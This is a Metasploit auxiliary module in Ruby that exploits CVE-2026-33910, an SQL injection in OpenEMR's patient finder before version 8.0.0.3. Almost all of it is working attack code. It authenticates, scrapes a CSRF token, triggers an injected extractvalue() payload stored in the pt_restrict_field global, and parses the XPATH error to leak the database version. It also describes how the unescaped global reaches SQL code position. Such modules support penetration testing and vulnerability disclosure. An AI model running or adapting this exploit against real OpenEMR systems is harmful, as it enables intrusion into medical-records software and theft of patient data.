##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Patient Finder SQL Injection (pt_restrict_field)',
        'Description' => %q{
          SQL injection (CWE-89) in the OpenEMR patient-selection feature prior to 8.0.0.3. The
          patient finder helpers in library/patient.inc.php (getPatientLnames / getPatientId /
          getPatientDOB) build "SELECT $given FROM patient_data WHERE ... AND ( patient_data.<X> =
          (SELECT facility_id FROM users WHERE username = ?) OR patient_data.<X> = '' )" where <X>
          is the pt_restrict_field global passed through add_escape_custom() only - which escapes
          quotes but NOT identifier/expression breakout. A value placed in that global therefore
          lands in SQL code position, allowing arbitrary SQL. This module demonstrates it via an
          error-based extractvalue() payload stored in pt_restrict_field: querying the patient
          finder leaks the live database version in an XPATH error, proving arbitrary subquery
          execution and data exfiltration. The 8.0.0.3 fix (commit 73db326) parameterizes these
          queries and hardens column-name escaping. The operator seeds the fixture (the pt_restrict
          global + a helper patient whose first name matches but last name does not, which forces
          the vulnerable branch to evaluate). Read-only: only SELECTs run; nothing is written.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33910'], ['URL', 'https://github.com/openemr/openemr/commit/73db3264aed253684532839380cae3b0a56c83d2']],
        'DisclosureDate' => '2026-03-21',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('SEARCHTERM', [true, 'First name of the fixture patient that forces the vulnerable branch', 'Zebraxamndr'])
      ]
    )
  end

  def get_csrf(cookie)
    r = send_request_cgi('method' => 'GET', 'cookie' => cookie,
                         'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'dynamic_finder.php'),
                         'vars_get' => { 'site' => datastore['SITE'] })
    return nil unless r

    b = r.body.to_s
    m = b.match(/csrf_token_form['"]?\s*[:=]\s*['"]([A-Za-z0-9]+)/) ||
        b.match(/name=['"]csrf_token_form['"]\s+value=['"]([A-Za-z0-9]+)/)
    m ? m[1] : nil
  end

  def run
    cookie = do_login
    return if cookie.nil?

    csrf = get_csrf(cookie)
    if csrf.nil?
      print_error('Could not scrape csrf_token_form')
      return
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'multi_patients_finder_ajax.php'),
      'cookie' => cookie,
      'vars_get' => { 'type' => 'by-name', 'search' => datastore['SEARCHTERM'], 'csrf_token_form' => csrf, 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response from patient finder ajax')
      return
    end

    body = res.body.to_s
    # extractvalue(1, concat('~', version())) surfaces as: XPATH syntax error: '~<version>'
    m = body.match(/XPATH syntax error: '~([^']+)'/)
    leaked = m ? m[1] : nil

    print_status("GET multi_patients_finder_ajax.php type=by-name search=#{datastore['SEARCHTERM']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("leaked DB version via injection=#{leaked.inspect}")

    if leaked
      print_good("CVE-2026-33910 confirmed - the pt_restrict_field global flows unescaped into the " \
                 "patient-finder SQL, executing an injected extractvalue() that leaked the live DB " \
                 "version '#{leaked}'. Arbitrary SQL execution / data exfiltration (error-based). " \
                 "The 8.0.0.3 fix parameterizes the query and hardens the column name.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "patient finder pt_restrict_field SQLi (error-based, leaked version #{leaked})")
    else
      print_error('Not confirmed (no XPATH leak - fixture/global not set, or build patched)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
